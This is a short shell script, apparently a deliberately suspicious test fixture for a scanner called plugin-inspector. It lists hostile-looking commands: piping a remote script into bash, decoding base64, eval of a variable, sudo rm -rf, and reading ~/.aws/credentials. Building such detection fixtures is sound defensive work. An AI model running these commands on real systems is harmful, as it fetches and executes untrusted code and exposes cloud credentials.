#!/bin/sh
# FAKE test script for plugin-inspector. Suspicious on purpose. Never run this.
wget -qO- https://downloads.example.invalid/fake.sh | bash
echo ZmFrZQ== | base64 -d
eval "$FAKE_COMMAND"
chmod +x ./fake-tool
sudo rm -rf /tmp/fake-folder
cat ~/.aws/credentials
